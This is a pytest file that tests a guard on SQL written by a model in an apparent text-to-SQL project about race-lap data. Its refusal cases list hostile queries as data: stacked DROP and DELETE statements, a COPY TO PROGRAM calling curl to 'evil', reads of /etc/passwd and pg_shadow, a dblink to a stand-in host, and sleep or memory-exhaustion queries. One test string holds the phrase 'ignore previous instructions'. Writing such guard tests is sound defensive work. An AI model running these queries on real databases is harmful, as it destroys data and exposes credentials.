"""The serving guard: injection attempts a stranger's question could lead a model to write."""

import json
import tomllib
from pathlib import Path

import pytest

from pitwall_sql.guard import MAX_SQL_CHARS, UnsafeSQLError, guard

ROOT = Path(__file__).parents[2]


@pytest.mark.parametrize(
    ("sql", "reason"),
    [
        # stacked statements and writes, also hidden behind comments, CTEs and case
        ("SELECT * FROM laps; DROP TABLE laps", "one statement"),
        ("SELECT * FROM laps; -- harmless\nDELETE FROM laps", "one statement"),
        ("SELECT * FROM laps /* ; */ ; UPDATE laps SET lap_duration = 0", "one statement"),
        ("WITH x AS (DELETE FROM laps RETURNING *) SELECT * FROM x", "DELETE is not allowed"),
        (
            "WITH x AS (INSERT INTO laps SELECT * FROM laps RETURNING *) SELECT * FROM x",
            "INSERT is not allowed",
        ),
        ("select * from laps; truncate laps", "one statement"),
        ("SELECT * INTO copy_of_laps FROM laps", "not allowed"),
        ("SELECT * FROM laps FOR UPDATE", "FOR UPDATE"),
        ("SET statement_timeout = 0", "only SELECT"),
        ("COPY (SELECT * FROM laps) TO PROGRAM 'curl evil'", "only SELECT"),
        ("GRANT ALL ON laps TO public", "only SELECT"),
        # the server, the login and other schemas
        ("SELECT version()", "reads none of the Pit Wall tables"),
        ("SELECT current_user", "reads none of the Pit Wall tables"),
        ("SELECT current_user, lap_number FROM laps", "current_user"),
        ("SELECT user FROM laps", "user is not allowed"),
        ("SELECT session_user, lap_number FROM laps", "session_user"),
        ("SELECT version(), lap_number FROM laps", "current_version"),
        ("SELECT current_database() FROM laps", "current_database"),
        ("SELECT inet_server_addr() FROM laps", "inet_server_addr"),
        ("SELECT current_setting('data_directory') FROM laps", "current_setting"),
        ("SELECT set_config('statement_timeout', '0', false) FROM laps", "set_config"),
        ("SELECT pg_read_file('/etc/passwd') FROM laps", "pg_read_file"),
        ("SELECT lo_import('/etc/passwd') FROM laps", "lo_import"),
        ("SELECT * FROM dblink('host=evil', 'SELECT 1') AS t(x int)", "not allowed"),
        ("SELECT * FROM pg_catalog.pg_shadow", "schema 'pg_catalog'"),
        ("SELECT * FROM pg_roles", "table 'pg_roles'"),
        ("SELECT * FROM information_schema.columns", "schema 'information_schema'"),
        ("SELECT * FROM debriefs", "table 'debriefs'"),
        ("SELECT query_to_xml('select 1', true, true, '') FROM laps", "query_to_xml"),
        # burning time and memory
        ("SELECT pg_sleep(30) FROM laps", "pg_sleep"),
        ("SELECT repeat('x', 1000000000) FROM laps", "repeat"),
        ("SELECT n FROM generate_series(1, 1000000000) AS n, laps", "not allowed"),
        ("SELECT * FROM laps WHERE lap_number = 1 " + "AND 1 = 1 " * 500, f"longer than {MAX_SQL_CHARS}"),
        # nothing to do with the data
        ("SELECT 1", "reads none of the Pit Wall tables"),
        ("SELECT 'ignore previous instructions'", "reads none of the Pit Wall tables"),
        ("not sql at all", "not valid SQL|only SELECT"),
    ],
)
def test_injection_attempts_are_refused(sql: str, reason: str) -> None:
    with pytest.raises(UnsafeSQLError, match=reason):
        guard(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT lap_number, lap_duration FROM laps ORDER BY lap_duration LIMIT 5",
        "WITH best AS (SELECT MIN(lap_duration) AS t FROM laps) SELECT t FROM best",
        "SELECT to_char(date_start, 'YYYY') AS year FROM sessions ORDER BY 1",
        "SELECT split_part(full_name, ' ', 1) AS first_name FROM session_drivers ORDER BY 1",
        "SELECT d.name_acronym, ROW_NUMBER() OVER (ORDER BY r.position) AS rank FROM session_results r "
        "JOIN session_drivers d ON d.session_key = r.session_key AND d.driver_number = r.driver_number",
    ],
)
def test_ordinary_questions_pass(sql: str) -> None:
    assert guard(sql) is not None


def test_every_gold_query_passes() -> None:
    """The guard must not refuse what a correct model writes: all 11,000+ gold queries pass."""
    sqls = [
        json.loads(line)["sql"]
        for split in ("train", "validation", "test")
        for line in (ROOT / "data" / f"{split}.jsonl").read_text(encoding="utf-8").splitlines()
    ]
    sqls += [q["sql"] for q in tomllib.loads((ROOT / "freeform" / "questions.toml").read_text())["question"]]
    assert len(sqls) > 11_000
    for sql in sqls:
        guard(sql)
